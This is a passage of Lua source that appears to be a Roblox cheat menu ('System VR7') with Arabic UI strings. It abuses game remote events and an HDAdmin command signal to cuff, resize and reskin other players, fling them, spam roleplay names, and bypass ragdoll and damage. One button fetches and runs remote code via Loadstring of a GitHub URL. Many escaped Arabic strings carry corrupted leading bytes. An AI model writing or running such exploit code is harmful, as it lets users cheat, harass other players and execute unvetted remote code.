                                                            SendNotify("System VR7", "\239\191\189\216\167\216\178\217\133 \217\138\217\131\217\136\217\134 \217\133\216\185\217\131 \217\131\217\132\216\168\216\180\216\169", 5)
                                                            return
                                                        end
                                                        if PlayersService[TargetPlayerName].Character.UpperTorso.Anchored then
                                                            SendNotify("System VR7", "\239\191\189\217\132\216\167\216\185\216\168 \217\133\216\170\216\172\217\133\216\175 \216\167\217\136 \217\133\217\131\217\132\216\168\216\180 \216\168\217\132 \216\167\216\179\216\167\216\179", 5)
                                                            return
                                                        end
                                                        if CuffTool and CuffTool.Parent == Game.Players.LocalPlayer.Backpack then
                                                            CuffTool.Parent = Game.Players.LocalPlayer.Character
                                                        end
                                                        wait()
                                                        CuffTool.RemoteEvent:FireServer(PlayersService[TargetPlayerName].Character.HumanoidRootPart, "Cuff")
                                                        wait(0.2)
                                                        CuffTool.RemoteEvent:FireServer(PlayersService[TargetPlayerName].Character.HumanoidRootPart, "Cuff")
                                                    end
                                                end)
                                            end)
                                            getgenv().BringPeopleButton.ToggleButton.MouseButton1Click:Connect(function()
                                                pcall(function()
                                                    if TargetPlayerName ~= nil then
                                                        local CuffToolInstance = GetCuff()
                                                        if not CuffToolInstance then
                                                            SendNotify("System VR7", "\239\191\189\216\167\216\178\217\133 \217\138\217\131\217\136\217\134 \217\133\216\185\217\131 \217\131\217\132\216\168\216\180\216\169", 5)
                                                            return
                                                        end
                                                        if PlayersService[TargetPlayerName].Character.UpperTorso.Anchored then
                                                            SendNotify("System VR7", "\239\191\189\217\132\216\167\216\185\216\168 \217\133\216\170\216\172\217\133\216\175 \216\167\217\136 \217\133\217\131\217\132\216\168\216\180 \216\168\217\132 \216\167\216\179\216\167\216\179", 5)
                                                            return
                                                        end
                                                        if CuffToolInstance and CuffToolInstance.Parent == Game.Players.LocalPlayer.Backpack then
                                                            CuffToolInstance.Parent = Game.Players.LocalPlayer.Character
                                                        end
                                                        CuffToolInstance.RemoteEvent:FireServer(PlayersService[TargetPlayerName].Character.HumanoidRootPart, "Cuff")
                                                        wait(0.01)
                                                        Game:GetService("ReplicatedStorage"):WaitForChild("HDAdminHDClient"):WaitForChild("Signals"):WaitForChild("RequestCommandSilent"):InvokeServer(Prefix .. "Char me 40")
                                                        Game:GetService("ReplicatedStorage"):WaitForChild("HDAdminHDClient"):WaitForChild("Signals"):WaitForChild("RequestCommandSilent"):InvokeServer(Prefix .. "unchar")
                                                    end
                                                end)
                                            end)
                                            getgenv().FreezePeopleButton.ToggleButton.MouseButton1Click:Connect(function()
                                                pcall(function()
                                                    local NearbyPlayers = GetNearPlayers(Game.Players.LocalPlayer, 15)
                                                    local PlayerIterator, PlayerTable, CurrentIndex = pairs(NearbyPlayers)
                                                    while true do
                                                        local CurrentPlayer
                                                        CurrentIndex, CurrentPlayer = PlayerIterator(PlayerTable, CurrentIndex)
                                                        if CurrentIndex == nil then
                                                            break
                                                        end
                                                        task.wait()
                                                        local HdAdminInterface = Game:GetService("Players").LocalPlayer.PlayerGui:WaitForChild("HDAdminInterface").MainFrame.Pages.Settings.Custom["AE1 Prefix"].SettingValue.TextBox.Text
                                                        Game:GetService("ReplicatedStorage"):WaitForChild("HDAdminHDClient"):WaitForChild("Signals"):WaitForChild("RequestCommandSilent"):InvokeServer(HdAdminInterface .. "Char " .. CurrentPlayer.Name .. " MachoStever1014")
                                                    end
                                                end)
                                            end)
                                            getgenv().SoundSkinButton.ToggleButton.MouseButton1Click:Connect(function()
                                                pcall(function()
                                                    local HdAdminSettings = Game:GetService("Players").LocalPlayer.PlayerGui:WaitForChild("HDAdminInterface").MainFrame.Pages.Settings.Custom["AE1 Prefix"].SettingValue.TextBox.Text
                                                    Game:GetService("ReplicatedStorage"):WaitForChild("HDAdminHDClient"):WaitForChild("Signals"):WaitForChild("RequestCommandSilent"):InvokeServer(HdAdminSettings .. "Char me MachoStever1014")
                                                end)
                                            end)
                                            getgenv().ChangeSkinsButton.ToggleButton.MouseButton1Click:Connect(function()
                                                pcall(function()
                                                    local NearbyPlayers = GetNearPlayers(Game.Players.LocalPlayer, 15)
                                                    local PlayerIterator, CurrentPlayerKey, PlayerIteratorIndex = pairs(NearbyPlayers)
                                                    while true do
                                                        local PlayerIteratorValue
                                                        PlayerIteratorIndex, PlayerIteratorValue = PlayerIterator(CurrentPlayerKey, PlayerIteratorIndex)
                                                        if PlayerIteratorIndex == nil then
                                                            break
                                                        end
                                                        task.wait()
                                                        local GuiElement = Game:GetService("Players").LocalPlayer.PlayerGui:WaitForChild("HDAdminInterface").MainFrame.Pages.Settings.Custom["AE1 Prefix"].SettingValue.TextBox.Text
                                                        Game:GetService("ReplicatedStorage"):WaitForChild("HDAdminHDClient"):WaitForChild("Signals"):WaitForChild("RequestCommandSilent"):InvokeServer(GuiElement .. "Size " .. PlayerIteratorValue.Name .. " 3")
                                                    end
                                                end)
                                            end)
                                            getgenv().ToggleColorChanger.ToggleButton.MouseButton1Click:Connect(function()
                                                ChangeToggleColor(getgenv().ToggleColorChanger.ToggleButton)
                                                if getgenv().ToggleColorChanger.ToggleButton.Ticket_Asset.ImageColor3 ~= Color3.fromRGB(0, 255, 0) then
                                                    wait(0.1)
                                                    Game.Players.LocalPlayer.Character.Humanoid:SetStateEnabled(Enum.HumanoidStateType.Seated, true)
                                                    Game.Players.LocalPlayer.Character.Humanoid.Sit = false
                                                else
                                                    while getgenv().ToggleColorChanger.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) do
                                                        wait()
                                                        pcall(function()
                                                            Game.Players.LocalPlayer.Character.Humanoid:SetStateEnabled(Enum.HumanoidStateType.Seated, false)
                                                            Game.Players.LocalPlayer.Character.Humanoid.Sit = false
                                                            Game.Players.LocalPlayer.Character.Humanoid.Sit = true
                                                        end)
                                                    end
                                                end
                                            end)
                                            LoadChatAlert()
                                        elseif game.PlaceId ~= 16796468251 then
                                            if game.PlaceId ~= 137893917173833 then
                                                LoadChatAlert()
                                            else
                                                SendNotify("\239\191\189\217\132\216\167\216\173\216\184\216\169", "\239\191\189\216\176\216\167 \216\167\217\132\217\133\216\167\216\168 \217\133\216\175\216\185\217\136\217\133 \217\133\217\134 \216\167\217\132\216\179\217\131\216\177\216\168\216\170 \216\170\217\136\216\172\216\175 \217\133\217\138\216\178\216\167\216\170 \216\174\216\167\216\181\217\135 \216\168\217\132\217\133\216\167\216\168", 5)
                                                getgenv().SoundSkinButton = CreateButtonWithText(GameSectionFrame, "Sound_Skin", "\239\191\189\217\131\217\134 \217\138\216\183\217\132\216\185 \216\181\217\136\216\170", UDim2.new(0, 25, 0, 225), "\239\191\189\216\167\216\170 \217\136\217\135\216\167\216\170", 0)
                                                getgenv().SoundSkinButton.ToggleButton.MouseButton1Click:Connect(function()
                                                    pcall(function()
                                                        local SettingsElement = Game:GetService("Players").LocalPlayer.PlayerGui:WaitForChild("HDAdminInterface").MainFrame.Pages.Settings.Custom["AE1 Prefix"].SettingValue.TextBox.Text
                                                        Game:GetService("ReplicatedStorage"):WaitForChild("HDAdminHDClient"):WaitForChild("Signals"):WaitForChild("RequestCommandSilent"):InvokeServer(SettingsElement .. "Char me MachoStever1014")
                                                    end)
                                                end)
                                                LoadChatAlert()
                                            end
                                        else
                                            SendNotify("\239\191\189\217\132\216\167\216\173\216\184\216\169", "\239\191\189\216\176\216\167 \216\167\217\132\217\133\216\167\216\168 \217\133\216\175\216\185\217\136\217\133 \217\133\217\134 \216\167\217\132\216\179\217\131\216\177\216\168\216\170 \216\170\217\136\216\172\216\175 \217\133\217\138\216\178\216\167\216\170 \216\174\216\167\216\181\217\135 \216\168\217\132\217\133\216\167\216\168", 5)
                                            getgenv().RainbowGui = CreateButtonWithText(GameSectionFrame, "Spam_Skins", "God Mode", UDim2.new(0, 25, 0, 225), "\239\191\189\217\131\216\167\216\175\217\133\217\138\216\169 \216\175\216\177\216\167\216\172\217\136\217\134", 0)
                                            spawn(function()
                                                while true do
                                                    wait(GetPing() + 0.1)
                                                    pcall(function()
                                                        if Game.Players.LocalPlayer.Character:FindFirstChild("Client") then
                                                            wait(2)
                                                            Game.Players.LocalPlayer.Character:FindFirstChild("Client"):Destroy()
                                                        end
                                                    end)
                                                end
                                            end)
                                            getgenv().RainbowGui.ToggleButton.MouseButton1Click:Connect(function()
                                                ChangeToggleColor(getgenv().RainbowGui.ToggleButton)
                                                if getgenv().RainbowGui.ToggleButton.Ticket_Asset.ImageColor3 ~= Color3.fromRGB(0, 255, 0) then
                                                    getgenv().God = false
                                                else
                                                    getgenv().God = true
                                                    while getgenv().God do
                                                        task.wait()
                                                        pcall(function()
                                                            if Game.Players.LocalPlayer.Character:FindFirstChild("ForceField", true) then
                                                                return
                                                            else
                                                                local CharacterRootCFrame = Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame
                                                                Game:GetService("ReplicatedStorage"):WaitForChild("Remotes"):WaitForChild("TeamChange"):FireServer(tostring(Game.Players.LocalPlayer.Team))
                                                                while true do
                                                                    task.wait()
                                                                    if Game.Players.LocalPlayer.Character:FindFirstChild("ForceField", true) then
                                                                        Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = CharacterRootCFrame
                                                                    end
                                                                    if Game.Players.LocalPlayer.Character:FindFirstChild("ForceField", true) then
                                                                    end
                                                                end
                                                            end
                                                        end)
                                                    end
                                                end
                                            end)
                                            LoadChatAlert()
                                        end
                                    else
                                        SendNotify("\239\191\189\217\132\216\167\216\173\216\184\216\169", "\239\191\189\216\176\216\167 \216\167\217\132\217\133\216\167\216\168 \217\133\216\175\216\185\217\136\217\133 \217\133\217\134 \216\167\217\132\216\179\217\131\216\177\216\168\216\170 \216\170\217\136\216\172\216\175 \217\133\217\138\216\178\216\167\216\170 \216\174\216\167\216\181\217\135 \216\168\217\132\217\133\216\167\216\168", 5)
                                        getgenv().RainbowGui = CreateButtonWithText(GameSectionFrame, "StreetSoccer", "\239\191\189\217\131\216\177\216\168\216\170 \217\131\217\136\216\177\216\169", UDim2.new(0, 25, 0, 225), "TPS:Street Soccer", 0)
                                        getgenv().RainbowGui.ToggleButton.MouseButton1Click:Connect(function()
                                            Loadstring(Game:HttpGet("https://raw.githubusercontent.com/Hm5011/hussain/refs/heads/main/Tps%3A%20Street%20Soccer"))()
                                            Game.CoreGui:FindFirstChild("VR7"):Destroy()
                                        end)
                                        LoadChatAlert()
                                    end
                                else
                                    getgenv().RainbowToggleButton = CreateButtonWithText(GameSectionFrame, "Spam_Skins", "\239\191\189\216\173\216\168 \217\131\217\134\217\136\216\178 \217\130\216\177\217\138\216\168\217\135", UDim2.new(0, 25, 0, 225), "\239\191\189\216\167\216\168 \216\167\217\132\217\131\216\180\216\170\217\135", 0)
                                    getgenv().RainbowToggleButton.ToggleButton.MouseButton1Click:Connect(function()
                                        ChangeToggleColor(getgenv().RainbowToggleButton.ToggleButton)
                                        if getgenv().RainbowToggleButton.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
                                            while getgenv().RainbowToggleButton.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) and wait(0.2) do
                                                local ColorInterpolator, CurrentColorIndex, NextColorIndex = ipairs(Workspace.ColorTableEntry:GetChildren())
                                                while true do
                                                    local ClickablePart
                                                    NextColorIndex, ClickablePart = ColorInterpolator(CurrentColorIndex, NextColorIndex)
                                                    if NextColorIndex == nil then
                                                        break
                                                    end
                                                    if ClickablePart.Transparency == 0 and ClickablePart:FindFirstChild("ClickDetector") then
                                                        Fireclickdetector(ClickablePart.ClickDetector)
                                                    end
                                                end
                                            end
                                        end
                                    end)
                                    LoadChatAlert()
                                end
                            else
                                SendNotify("\239\191\189\217\132\216\167\216\173\216\184\216\169", "\239\191\189\216\176\216\167 \216\167\217\132\217\133\216\167\216\168 \217\133\216\175\216\185\217\136\217\133 \217\133\217\134 \216\167\217\132\216\179\217\131\216\177\216\168\216\170 \216\170\217\136\216\172\216\175 \217\133\217\138\216\178\216\167\216\170 \216\174\216\167\216\181\217\135 \216\168\217\132\217\133\216\167\216\168", 5)
                                getgenv().RainbowToggleButton = CreateButtonWithText(TargetSectionFrame, "Bring_People", "\239\191\189\216\173\216\168", UDim2.new(0, 210, 0, 400), "\239\191\189\216\167\216\168 \216\167\217\132\216\168\217\138\217\136\216\170", 0)
                                getgenv().TeleportButton = CreateButtonWithText(TargetSectionFrame, "Bring_People", "\239\191\189\216\170\217\132", UDim2.new(0, 25, 0, 450), "\239\191\189\216\167\216\168 \216\167\217\132\216\168\217\138\217\136\216\170", 0)
                                getgenv().ToggleButton = CreateButtonWithText(GameSectionFrame, "Spam_Skins", "\239\191\189\216\168\216\167\217\133 \216\167\216\179\217\133\216\167\216\161", UDim2.new(0, 25, 0, 225), "\239\191\189\216\167\216\168 \216\167\217\132\216\168\217\138\217\136\216\170", 0)
                                TargetSectionFrame.CanvasSize = UDim2.new(0, 0, 1.5, 0)
                                getgenv().RainbowToggleButton.ToggleButton.MouseButton1Click:Connect(function()
                                    if TargetPlayerName ~= nil then
                                        BrookBring(TargetPlayerName, true)
                                    end
                                end)
                                getgenv().TeleportButton.ToggleButton.MouseButton1Click:Connect(function()
                                    if TargetPlayerName ~= nil then
                                        BrookBring(TargetPlayerName, false)
                                    end
                                end)
                                getgenv().ToggleButton.ToggleButton.MouseButton1Click:Connect(function()
                                    ChangeToggleColor(getgenv().ToggleButton.ToggleButton)
                                    if getgenv().ToggleButton.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
                                        local TeleportData = {
                                            "\239\191\189\216\180\217\130\217\131",
                                            "\239\191\189\217\132\217\138 \217\130\216\175\216\167\217\133\217\138 \217\136\216\181\216\174",
                                            "\239\191\189\217\135\217\138\217\134\217\131",
                                            "\239\191\189\217\130\216\178 \216\168\216\179",
                                            "\239\191\189\217\134\216\167 \216\185\217\133\217\131",
                                            "\239\191\189\216\177\217\131\216\168\217\131",
                                            "\239\191\189\217\138\216\167\217\131\217\131\217\133",
                                            "\239\191\189\216\167\216\172 \216\177\216\167\216\179\217\131",
                                            "\239\191\189\217\134\216\185\216\167\217\132\217\138 \216\167\216\168\217\136\217\131",
                                            "\239\191\189\217\131\216\167\217\129\216\173\216\169 \216\167\217\132\216\177\217\136\217\132",
                                            "\239\191\189\216\167\216\186\216\183\217\135\217\133\239\191\189\239\191\189\239\191\189\239\191\189\239\191\189\239\191\189",
                                            "\239\191\189\216\174\216\177\217\138\216\168 \216\185\217\132\217\137 \216\167\217\132\216\177\217\136\217\132",
                                            "\239\191\189\217\134\216\185\216\167\217\132\217\138 \216\181\216\167\216\173\216\168 \216\167\217\132\217\133\216\167\216\168 \217\136\217\133\216\180\216\177\217\129\217\138\217\134\217\135",
                                            "\239\191\189\216\172\217\132\217\138 \217\129\217\138\217\131",
                                            "\239\191\189\217\132\216\167 \216\167\217\134\216\168\216\173",
                                            "\239\191\189\217\132\217\138\217\131 \217\133\216\182\216\186\217\136\216\183 \217\133\217\134\217\138",
                                            "\239\191\189\216\178 \216\167\217\133\217\135\216\167 \216\168\216\179",
                                            "\239\191\189\217\132\217\138 \217\130\216\175\216\167\217\133\217\138 \217\131\217\132\216\168",
                                            "\239\191\189\217\134\216\185\216\167\217\132\217\138 \217\131\217\132 \216\167\217\132\217\138 \216\182\216\167\216\186\216\183\217\135\217\133 \226\156\140\239\184\143",
                                            "\239\191\189\217\134\216\167 \217\129\216\173\217\132 \216\167\217\132\217\133\216\167\216\168",
                                            "\239\191\189\217\134\216\168\216\185 \216\167\217\132\217\133\216\177\216\172\217\132\217\135 \217\135\217\134\216\167"
                                        }
                                        local RainbowColorIndex = 0
                                        while getgenv().ToggleButton.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) and task.wait(0.3) do
                                            local RandomNameIndex = TeleportData[math.random(1, # TeleportData)]
                                            Game:GetService("ReplicatedStorage"):WaitForChild("RE"):WaitForChild("1RPNam1eTex1t"):FireServer("RolePlayName", RandomNameIndex)
                                            RainbowColorIndex = RainbowColorIndex + 1
                                            if RainbowColorIndex >= 5 then
                                                Game:GetService("ReplicatedStorage"):WaitForChild("RE"):WaitForChild("1RPNam1eColo1r"):FireServer("PickingRPNameColor", Color3.new(math.random(0, 1), math.random(0, 1), math.random(0, 1)))
                                                RainbowColorIndex = 0
                                            end
                                        end
                                    end
                                end)
                                LoadChatAlert()
                            end
                        else
                            SendNotify("\239\191\189\217\132\216\167\216\173\216\184\216\169", "\239\191\189\216\176\216\167 \216\167\217\132\217\133\216\167\216\168 \217\133\216\175\216\185\217\136\217\133 \217\133\217\134 \216\167\217\132\216\179\217\131\216\177\216\168\216\170 \216\170\217\136\216\172\216\175 \217\133\217\138\216\178\216\167\216\170 \216\174\216\167\216\181\217\135 \216\168\217\132\217\133\216\167\216\168", 5)
                            getgenv().RainbowGui = CreateButtonWithText(GameSectionFrame, "Ball_Fling", "\239\191\189\217\132\217\134\217\130 \217\131\217\136\216\177\216\169", UDim2.new(0, 25, 0, 225), "\239\191\189\216\175\217\133\217\134 \216\167\217\136\217\132\216\167\216\175 \217\136\216\168\217\134\216\167\216\170", 0)
                            getgenv().RainbowGui.ToggleButton.MouseButton1Click:Connect(function()
                                ChangeToggleColor(getgenv().RainbowGui.ToggleButton)
                                if getgenv().RainbowGui.ToggleButton.Ticket_Asset.ImageColor3 ~= Color3.fromRGB(0, 255, 0) then
                                    getgenv().Loopfling = false
                                else
                                    getgenv().Loopfling = true
                                    if not getgenv().Working then
                                        if Workspace:FindFirstChild("Ball", true) then
                                            SendNotify("\239\191\189\217\132\216\167\216\173\216\184\216\169", "\239\191\189\216\176\216\167 \216\167\216\174\216\170\217\129\216\170 \216\167\217\132\217\131\217\136\216\177\216\169 \216\179\217\136\217\129 \216\170\216\172\216\175\217\135\216\167 \217\129\217\138 \216\167\217\132\217\133\217\132\216\185\216\168", 5)
                                            Flinger(Workspace:FindFirstChild("Ball", true))
                                        else
                                            SendNotify("\239\191\189\216\183\216\167", "\239\191\189\216\176\216\177\216\167 \217\132\216\167\217\138\217\136\216\172\216\175 \217\131\217\136\216\177\216\169 \217\129\217\138 \216\167\217\132\216\179\217\138\216\177\217\129\216\177 \217\138\216\177\216\172\217\137 \216\170\216\186\217\138\217\138\216\177 \216\167\217\132\216\179\217\138\216\177\217\129\216\177", 5)
                                        end
                                    end
                                end
                            end)
                            LoadChatAlert()
                        end
                    else
                        SendNotify("\239\191\189\217\132\216\167\216\173\216\184\216\169", "\239\191\189\216\176\216\167 \216\167\217\132\217\133\216\167\216\168 \217\133\216\175\216\185\217\136\217\133 \217\133\217\134 \216\167\217\132\216\179\217\131\216\177\216\168\216\170 \216\170\217\136\216\172\216\175 \217\133\217\138\216\178\216\167\216\170 \216\174\216\167\216\181\217\135 \216\168\217\132\217\133\216\167\216\168", 10)
                        getgenv().RainbowGui = CreateButtonWithText(GameSectionFrame, "Ball_Fling", "\239\191\189\217\132\217\134\217\130 \217\131\217\136\216\177\216\169", UDim2.new(0, 25, 0, 225), "\239\191\189\216\167\216\168 \216\167\217\132\217\133\216\175\216\177\216\179\216\169", 0)
                        getgenv().RainbowToggleButton = CreateButtonWithText(GameSectionFrame, "Teleport_To_Parkour", "\239\191\189\216\167\216\177\217\131\217\136\216\177", UDim2.new(0, 210, 0, 275), "\239\191\189\216\167\216\168 \216\167\217\132\217\133\216\175\216\177\216\179\216\169", 0)
                        getgenv().TeleportButton = CreateButtonWithText(GameSectionFrame, "VehicleFling_Button", "\239\191\189\217\132\217\134\217\130 \216\175\216\177\216\167\216\172\216\169", UDim2.new(0, 210, 0, 225), "\239\191\189\216\167\216\168 \216\167\217\132\217\133\216\175\216\177\216\179\216\169", 0)
                        getgenv().ToggleButton = CreateButtonWithText(GameSectionFrame, "Teleport_To_Secret", "\239\191\189\217\131\216\167\217\134 \216\179\216\177\217\138", UDim2.new(0, 25, 0, 275), "\239\191\189\216\167\216\168 \216\167\217\132\217\133\216\175\216\177\216\179\216\169", 0)
                        getgenv().RainbowGui.ToggleButton.MouseButton1Click:Connect(function()
                            ChangeToggleColor(getgenv().RainbowGui.ToggleButton)
                            if getgenv().RainbowGui.ToggleButton.Ticket_Asset.ImageColor3 ~= Color3.fromRGB(0, 255, 0) then
                                getgenv().Loopfling = false
                            else
                                getgenv().Loopfling = true
                                if not getgenv().Working then
                                    if Workspace.Football:FindFirstChild("Football") then
                                        SendNotify("\239\191\189\217\132\216\167\216\173\216\184\216\169", "\239\191\189\216\176\216\167 \216\167\216\174\216\170\217\129\216\170 \216\167\217\132\217\131\217\136\216\177\216\169 \216\179\217\136\217\129 \216\170\216\172\216\175\217\135\216\167 \217\129\217\138 \216\167\217\132\217\133\217\132\216\185\216\168", 5)
                                        Flinger(Workspace.Football.Football)
                                    else
                                        SendNotify("\239\191\189\216\183\216\167", "\239\191\189\216\176\216\177\216\167 \217\132\216\167\217\138\217\136\216\172\216\175 \217\131\217\136\216\177\216\169 \217\129\217\138 \216\167\217\132\216\179\217\138\216\177\217\129\216\177 \217\138\216\177\216\172\217\137 \216\170\216\186\217\138\217\138\216\177 \216\167\217\132\216\179\217\138\216\177\217\129\216\177", 5)
                                    end
                                end
                            end
                        end)
                        getgenv().TeleportButton.ToggleButton.MouseButton1Click:Connect(function()
                            ChangeToggleColor(getgenv().TeleportButton.ToggleButton)
                            if getgenv().TeleportButton.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
                                SendNotify("\239\191\189\217\132\216\167\216\173\216\184\216\169", "\239\191\189\216\167\216\176 \216\167\217\132\216\167\217\133\216\177 \217\138\216\183\217\138\216\177 \216\167\217\138 \216\180\216\174\216\181 \217\138\216\181\216\175\217\133 \216\168\216\175\216\177\216\167\216\172\216\170\217\131 \217\136\216\167\217\134\216\170 \216\170\216\179\217\136\217\130\217\135\216\167", 10)
                                local VerticalVelocity = 0.1
                                while getgenv().TeleportButton.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) do
                                    task.wait()
                                    Game:GetService("RunService").Heartbeat:Wait()
                                    local PlayerCharacter = Game.Players.LocalPlayer.Character
                                    if PlayerCharacter then
                                        PlayerCharacter = PlayerCharacter:FindFirstChild("HumanoidRootPart")
                                    end
                                    if PlayerCharacter then
                                        local CurrentVelocity = PlayerCharacter.Velocity
                                        PlayerCharacter.Velocity = CurrentVelocity * 1000 + Vector3.new(0, 1000, 0)
                                        Game:GetService("RunService").RenderStepped:Wait()
                                        PlayerCharacter.Velocity = CurrentVelocity
                                        Game:GetService("RunService").Stepped:Wait()
                                        PlayerCharacter.Velocity = CurrentVelocity + Vector3.new(0, VerticalVelocity, 0)
                                        VerticalVelocity = - VerticalVelocity
                                    end
                                    local PlayerIterator, PlayerList, PlayerIndex = ipairs(Game.Players:GetPlayers())
                                    while true do
                                        local CurrentPlayer
                                        PlayerIndex, CurrentPlayer = PlayerIterator(PlayerList, PlayerIndex)
                                        if PlayerIndex == nil then
                                            break
                                        end
                                        if CurrentPlayer ~= Game.Players.LocalPlayer then
                                            local ChildIterator, ChildList, CurrentIndex = ipairs(CurrentPlayer:GetChildren())
                                            while true do
                                                local ChildInstance
                                                CurrentIndex, ChildInstance = ChildIterator(ChildList, CurrentIndex)
                                                if CurrentIndex == nil then
                                                    break
                                                end
                                                if ChildInstance:IsA("BasePart") then
                                                    ChildInstance.CanCollide = false
                                                end
                                            end
                                        end
                                    end
                                end
                            end
                        end)
                        getgenv().ToggleButton.ToggleButton.MouseButton1Click:Connect(function()
                            TeleportTO(162, - 89, 396, "pos", nil)
                        end)
                        getgenv().RainbowToggleButton.ToggleButton.MouseButton1Click:Connect(function()
                            TeleportTO(69, - 358, - 2326, "pos", nil)
                        end)
                        LoadChatAlert()
                    end
                else
                    SendNotify("\239\191\189\217\132\216\167\216\173\216\184\216\169", "\239\191\189\216\176\216\167 \216\167\217\132\217\133\216\167\216\168 \217\133\216\175\216\185\217\136\217\133 \217\133\217\134 \216\167\217\132\216\179\217\131\216\177\216\168\216\170 \216\170\217\136\216\172\216\175 \217\133\217\138\216\178\216\167\216\170 \216\174\216\167\216\181\217\135 \216\168\217\132\217\133\216\167\216\168", 10)
                    getgenv().RainbowGui = CreateButtonWithText(GameSectionFrame, "Spam_Skins", "\239\191\189\216\182\216\167\216\175 \216\177\216\167\217\130\216\175\217\136\217\132", UDim2.new(0, 25, 0, 225), "\239\191\189\216\167\216\168 \216\177\216\167\217\130\216\175\217\136\217\132", 0)
                    getgenv().RainbowToggleButton = CreateButtonWithText(GameSectionFrame, "Spam_Skins", "\239\191\189\217\129\216\172\217\138\216\177 \216\167\217\132\216\186\216\167\217\133", UDim2.new(0, 210, 0, 225), "\239\191\189\216\167\216\168 \216\177\216\167\217\130\216\175\217\136\217\132", 0)
                    getgenv().RainbowGui.ToggleButton.MouseButton1Click:Connect(function()
                        ChangeToggleColor(getgenv().RainbowGui.ToggleButton)
                        if getgenv().RainbowGui.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
                            SendNotify("System VR7", "\239\191\189\216\167\217\131\216\175 \216\167\217\134\217\131 \217\136\216\167\217\130\217\129 \217\130\216\168\217\132 \217\132\216\167\216\170\217\129\216\185\217\132\217\135", 5)
                            while getgenv().RainbowGui.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) do
                                task.wait()
                                pcall(function()
                                    if Game.Players.LocalPlayer.Character["Local Ragdoll"].Enabled then
                                        Game.Players.LocalPlayer.Character["Local Ragdoll"].Enabled = false
                                    end
                                end)
                            end
                            pcall(function()
                                Game.Players.LocalPlayer.Character["Local Ragdoll"].Enabled = true
                            end)
                        end
                    end)
                    getgenv().RainbowToggleButton.ToggleButton.MouseButton1Click:Connect(function()
                        ChangeToggleColor(getgenv().RainbowToggleButton.ToggleButton)
                        if getgenv().RainbowToggleButton.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
                            SendNotify("System VR7", "\239\191\189\216\167\217\131\216\175 \216\167\217\134\217\131 \217\136\216\167\217\130\217\129 \217\130\216\168\217\132 \217\132\216\167\216\170\217\129\216\185\217\132\217\135", 5)
                            while getgenv().RainbowToggleButton.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) do
                                task.wait()
                                pcall(function()
                                    if Game.Players.LocalPlayer.Character["Local Ragdoll"].Enabled then
                                        Game.Players.LocalPlayer.Character["Local Ragdoll"].Enabled = false
                                    end
                                end)
                                local MineIterator, MineList, MineIterator = ipairs(Workspace.Minefield.Mines:GetChildren())
                                while true do
                                    local CurrentMine
                                    MineIterator, CurrentMine = MineIterator(MineList, MineIterator)
                                    if MineIterator == nil then
                                        break
                                    end
                                    wait()
                                    pcall(function()
                                        if CurrentMine:IsA("Model") then
                                            Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = CurrentMine.WorldPivot
                                        end
                                    end)
                                end
                            end
                            pcall(function()
                                Game.Players.LocalPlayer.Character["Local Ragdoll"].Enabled = true
                            end)
                        end
                    end)
                    LoadChatAlert()
                end
            else
                SendNotify("\239\191\189\217\132\216\167\216\173\216\184\216\169", "\239\191\189\216\176\216\167 \216\167\217\132\217\133\216\167\216\168 \217\133\216\175\216\185\217\136\217\133 \217\133\217\134 \216\167\217\132\216\179\217\131\216\177\216\168\216\170 \216\170\217\136\216\172\216\175 \217\133\217\138\216\178\216\167\216\170 \216\174\216\167\216\181\217\135 \216\168\217\132\217\133\216\167\216\168", 10)
                getgenv().RainbowGui = CreateButtonWithText(GameSectionFrame, "Spam_Skins", "\239\191\189\216\182\216\167\216\175 \216\177\216\167\217\130\216\175\217\136\217\132", UDim2.new(0, 25, 0, 225), "\239\191\189\216\167\216\168 \216\177\216\167\217\130\216\175\217\136\217\132", 0)
                getgenv().RainbowToggleButton = CreateButtonWithText(GameSectionFrame, "Spam_Skins", "\239\191\189\217\129\216\172\217\138\216\177 \216\167\217\132\216\186\216\167\217\133", UDim2.new(0, 210, 0, 225), "\239\191\189\216\167\216\168 \216\177\216\167\217\130\216\175\217\136\217\132", 0)
                getgenv().RainbowGui.ToggleButton.MouseButton1Click:Connect(function()
                    ChangeToggleColor(getgenv().RainbowGui.ToggleButton)
                    if getgenv().RainbowGui.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
                        while getgenv().RainbowGui.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) do
                            task.wait()
                            pcall(function()
                                if Game.Players.LocalPlayer.IsRagdoll.Value then
                                    Game.Players.LocalPlayer.IsRagdoll.Value = false
                                    Game.Players.LocalPlayer.Character.Humanoid:ChangeState(Enum.HumanoidStateType.GettingUp)
                                    Game.Players.LocalPlayer.Character.Animate.Enabled = true
                                end
                                if Game.Players.LocalPlayer.Character.Main.RagdollMe.Enabled then
                                    Game.Players.LocalPlayer.Character.Main.RagdollMe.Enabled = false
                                end
                            end)
                        end
                        pcall(function()
                            Game.Players.LocalPlayer.Character.Main.RagdollMe.Enabled = true
                        end)
                    end
                end)
                getgenv().RainbowToggleButton.ToggleButton.MouseButton1Click:Connect(function()
                    ChangeToggleColor(getgenv().RainbowToggleButton.ToggleButton)
                    if getgenv().RainbowToggleButton.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
                        while getgenv().RainbowToggleButton.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) do
                            task.wait()
                            pcall(function()
                                if Game.Players.LocalPlayer.IsRagdoll.Value then
                                    Game.Players.LocalPlayer.IsRagdoll.Value = false
